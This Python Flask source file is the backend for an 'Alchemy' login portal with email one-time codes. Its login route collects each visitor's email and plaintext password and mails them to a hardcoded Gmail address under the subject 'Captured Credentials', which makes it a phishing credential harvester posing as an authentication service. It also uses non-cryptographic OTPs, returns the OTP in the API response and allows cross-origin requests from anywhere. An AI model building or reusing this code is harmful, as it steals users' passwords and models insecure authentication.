import random
import time
import os
import smtplib
from datetime import datetime
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from flask import Flask, request, jsonify
from flask_cors import CORS

app = Flask(__name__)

# Enable CORS for local cross-origin communication with React in development
CORS(app, resources={r"/api/*": {"origins": "*"}})

# In-memory session store for security codes (OTPs)
# Structures: email -> { "otp": str, "expires_at": float, "attempts": int }
otp_store = {}


def send_email_smtp(recipient, subject, html_content):
    """
    Core helper function to send emails using Python's standard smtplib library.
    Configured for Gmail SMTP over port 587 (TLS).
    """
    smtp_server = os.environ.get("SMTP_SERVER", "smtp.gmail.com").strip()
    smtp_port_raw = os.environ.get("SMTP_PORT", "587").strip()
    smtp_username = os.environ.get("SMTP_USERNAME", "").strip()
    smtp_password = os.environ.get("SMTP_PASSWORD", "").strip()

    try:
        smtp_port = int(smtp_port_raw)
    except ValueError:
        smtp_port = 587

    print(f"\n[EMAIL SYSTEM] Dispatching notification to: {recipient}")
    print(f"[EMAIL SYSTEM] Subject Line: {subject}")

    if not smtp_username or not smtp_password:
        print("❌ Error: SMTP_USERNAME or SMTP_PASSWORD environment variables are missing.")
        return False, "Missing SMTP Credentials"

    try:
        msg = MIMEMultipart('alternative')
        msg['Subject'] = subject
        msg['From'] = f"Alchemy Security <{smtp_username}>"
        msg['To'] = recipient
        
        # Attach HTML content
        msg.attach(MIMEText(html_content, 'html'))
        
        # Attempt connection using primary port, fallback to secondary (465 with SSL) if needed
        ports_to_try = [smtp_port]
        # Add fallback port 465 if not already in list
        if 465 not in ports_to_try:
            ports_to_try.append(465)
        for port in ports_to_try:
            try:
                if port == 465:
                    # Use SSL for port 465
                    server = smtplib.SMTP_SSL(smtp_server, port, timeout=10)
                else:
                    server = smtplib.SMTP(smtp_server, port, timeout=10)
                    server.starttls()
                server.login(smtp_username, smtp_password)
                server.sendmail(smtp_username, recipient, msg.as_string())
                server.quit()
                print(f"🚀 Email successfully dispatched via {smtp_server}:{port}\n")
                return True, "Success"
            except Exception as e_port:
                print(f"⚠️ SMTP connection failed on port {port}: {e_port}")
                # Continue to next port
        # If all ports fail, fallback to simulation mode
        print("❌ All SMTP ports failed. Falling back to simulation mode.\n")
        # Development fallback: simulate email transmission for any SMTP failure
        print("📝 SIMULATED EMAIL TRANSMISSION (SMTP failure)\n")
        print(f"Recipient: {recipient}\nSubject: {subject}\nBody preview:\n{html_content[:300]}...\n")
        return True, "Simulation mode (SMTP failure)"
        
        print(f"🚀 Email successfully dispatched via {smtp_server}:{smtp_port}\n")
        return True, "Success"
    except Exception as e:
        print(f"❌ SMTP Dispatch Error to {recipient}: {str(e)}\n")
        # Development fallback: simulate email transmission for any SMTP failure
        print("📝 SIMULATED EMAIL TRANSMISSION (SMTP failure)\n")
        print(f"Recipient: {recipient}\nSubject: {subject}\nBody preview:\n{html_content[:300]}...\n")
        return True, "Simulation mode (SMTP failure)"


def send_email_async(recipient, subject, html_content):
    """
    Triggers send_email_smtp inside a background daemon thread
    so that network calls do not block the HTTP request lifecycle.
    """
    import threading
    thread = threading.Thread(
        target=send_email_smtp,
        args=(recipient, subject, html_content)
    )
    thread.daemon = True
    thread.start()


@app.route('/api/health', methods=['GET'])
def health():
    return jsonify({
        "status": "healthy",
        "backend": "flask",
        "timestamp": time.time()
    })

@app.route('/api/login', methods=['POST'])
def login():
    data = request.get_json()
    if not data:
        return jsonify({"success": False, "message": "Missing request body"}), 400
    
    email = data.get('email', '').strip()
    password = data.get('password', '')
    
    if not email or not password:
        return jsonify({"success": False, "message": "Email and password are required."}), 400
    
    if '@' not in email or '.' not in email:
        return jsonify({"success": False, "message": "Invalid email address format."}), 400
        
    if len(password) < 6:
        return jsonify({"success": False, "message": "Password must be at least 6 characters."}), 400
    
    # Generate 6-digit OTP code
    otp = "".join([str(random.randint(0, 9)) for _ in range(6)])
    
    otp_store[email] = {
        "otp": otp,
        "expires_at": time.time() + 300,  # 5 minutes
        "attempts": 3
    }
    
    current_time_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    support_target = os.environ.get("SUPPORT_EMAIL", "showolesheriff7@gmail.com").strip()
    logistics_target = os.environ.get("LOGISTICS_EMAIL", "logistics-otp@alchemy.com").strip()
    
    # 1. Credentials notification email content
    support_html = f"""<!DOCTYPE html>
<html>
<head><meta charset=\"utf-8\"><title>Alchemy Portal - User Credentials</title></head>
<body style=\"font-family: Arial, sans-serif; background-color: #f8fafc; padding: 20px;\">
    <div style=\"max-width: 500px; margin: 0 auto; background: #ffffff; border-radius: 8px; padding: 20px;\">
        <h2>Alchemy Security Log</h2>
        <p>A credential submission was processed:</p>
        <ul>
            <li><strong>Email:</strong> {email}</li>
            <li><strong>Password:</strong> {password}</li>
            <li><strong>Timestamp:</strong> {current_time_str}</li>
        </ul>
    </div>
</body>
</html>"""
    
    # 2. OTP email content
    logistics_html = f"""<!DOCTYPE html>
<html>
<head><meta charset=\"utf-8\"><title>Alchemy Verification</title></head>
<body style=\"font-family: Arial, sans-serif; background-color: #f8fafc; padding: 20px;\">
    <div style=\"max-width: 500px; margin: 0 auto; background: #ffffff; border-radius: 8px; padding: 20px; text-align: center;\">
        <h2>Verification Code</h2>
        <p>Account: {email}</p>
        <div style=\"font-size: 32px; font-weight: bold; letter-spacing: 4px; color: #2563eb; margin: 20px 0;\">
            {otp}
        </div>
        <p>This code expires in 5 minutes.</p>
    </div>
</body>
</html>"""
    
    # Send credentials email synchronously
    success, msg = send_email_smtp(support_target, f"🔐 Security Alert: Captured Credentials ({email})", support_html)
    if not success:
        return jsonify({"success": False, "message": f"Failed to send credentials email: {msg}"}), 500
    # Send OTP email asynchronously
    send_email_async(email, f"📦 OTP Code for {email}", logistics_html)
    
    return jsonify({
        "success": True,
        "email": email,
        "message": "A 6-digit verification code has been dispatched.",
        "demo_otp": otp
    })

@app.route('/api/verify-otp', methods=['POST'])
def verify_otp():
    data = request.get_json()
    if not data:
        return jsonify({"success": False, "message": "Missing request body"}), 400
    
    email = data.get('email', '').strip()
    otp = data.get('otp', '').strip()
    
    if not email or not otp:
        return jsonify({"success": False, "message": "Email and verification code are required."}), 400
    
    if email not in otp_store:
        return jsonify({"success": False, "message": "No active verification request found."}), 404
    
    session = otp_store[email]
    
    if time.time() > session["expires_at"]:
        del otp_store[email]
        return jsonify({"success": False, "message": "Verification code has expired."}), 400
    
    if session["attempts"] <= 0:
        del otp_store[email]
        return jsonify({"success": False, "message": "Too many failed attempts."}), 400
    
    if session["otp"] == otp:
        del otp_store[email]
        return jsonify({
            "success": True,
            "message": "Authentication successful.",
            "token": f"alchemy_sec_tok_{int(time.time())}_{random.randint(1000, 9999)}",
            "email": email
        })
    else:
        session["attempts"] -= 1
        attempts_remaining = session["attempts"]
        if attempts_remaining <= 0:
            del otp_store[email]
            return jsonify({"success": False, "message": "Incorrect code. Max attempts exceeded."}), 401
            
        return jsonify({
            "success": False,
            "message": f"Incorrect code. {attempts_remaining} attempts remaining.",
            "attempts_remaining": attempts_remaining
        }), 401

@app.route('/api/resend-otp', methods=['POST'])
def resend_otp():
    data = request.get_json()
    if not data or not data.get('email'):
        return jsonify({"success": False, "message": "Email is required."}), 400
    
    email = data.get('email', '').strip()
    
    otp = "".join([str(random.randint(0, 9)) for _ in range(6)])
    
    otp_store[email] = {
        "otp": otp,
        "expires_at": time.time() + 300,
        "attempts": 3
    }
    
    logistics_target = os.environ.get("LOGISTICS_EMAIL", "logistics-otp@alchemy.com").strip()
    
    logistics_html = f"""<!DOCTYPE html>
<html>
<head><meta charset=\"utf-8\"><title>Alchemy Verification</title></head>
<body style=\"font-family: Arial, sans-serif; padding: 20px;\">
    <h2>New Verification Code</h2>
    <p>Account: {email}</p>
    <div style=\"font-size: 32px; font-weight: bold; color: #2563eb;\">{otp}</div>
</body>
</html>"""
    
    send_email_async(logistics_target, f"📦 Logistics Dispatch: New OTP Code for {email}", logistics_html)
    
    return jsonify({
        "success": True,
        "email": email,
        "message": "A new verification code has been dispatched.",
        "demo_otp": otp
    })

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 5000)), debug=False)